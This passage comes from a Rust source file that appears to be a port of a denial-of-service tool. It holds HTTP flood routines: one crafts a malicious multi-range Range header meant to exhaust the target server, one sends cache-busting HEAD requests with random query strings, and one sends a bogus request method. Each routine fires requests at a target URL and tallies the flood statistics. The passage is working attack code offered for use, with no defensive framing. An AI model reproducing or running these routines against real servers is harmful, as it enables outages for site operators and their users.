        .map(|i| format!("5-{i}"))
        .collect::<Vec<_>>()
        .join(",");
    let range_val = format!("bytes=0-,{tail}");
    let mut h = common_headers(target, cfg, false)?;
    h.insert(
        HeaderName::from_static("range"),
        HeaderValue::from_str(&range_val).map_err(|e| MhdosError::BadProxyLine(e.to_string()))?,
    );
    let req = client.get(target.clone()).headers(h).build()?;
    let len = estimate_request_len(&req);
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let _ = res.bytes().await?;
    Ok(())
}

async fn exec_gsb(client: &Client, target: &Url, cfg: &L7Config, stats: &FloodStats) -> Result<()> {
    let mut u = target.clone();
    let qs = format!("qs={}", rand_str(6));
    match u.query() {
        Some(ex) => u.set_query(Some(&format!("{ex}&{qs}"))),
        None => u.set_query(Some(&qs)),
    }
    let mut h = common_headers(target, cfg, false)?;
    insert_even_headers(&mut h)?;
    let req = client.head(u).headers(h).build()?;
    let len = estimate_request_len(&req);
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let _ = res.bytes().await?;
    Ok(())
}

async fn exec_null(
    client: &Client,
    target: &Url,
    cfg: &L7Config,
    stats: &FloodStats,
) -> Result<()> {
    let method =
        Method::from_bytes(b"REQUESTS").map_err(|e| MhdosError::BadProxyLine(e.to_string()))?;
    let req = client
        .request(method, target.clone())
        .headers(common_headers(target, cfg, true)?)
        .build()?;
    let len = estimate_request_len(&req);
    let started = Instant::now();
    let res = client.execute(req).await?;
    stats.record_send(len);
    stats.record_response(res.status().as_u16(), started.elapsed());
    let _ = res.bytes().await?;
    Ok(())
}

pub(crate) fn estimate_request_len(req: &reqwest::Request) -> u64 {
    let mut n = req.method().as_str().len() as u64 + req.url().as_str().len() as u64;
    for (k, v) in req.headers() {
        n += k.as_str().len() as u64 + 2 + v.len() as u64;
    }
    n
}
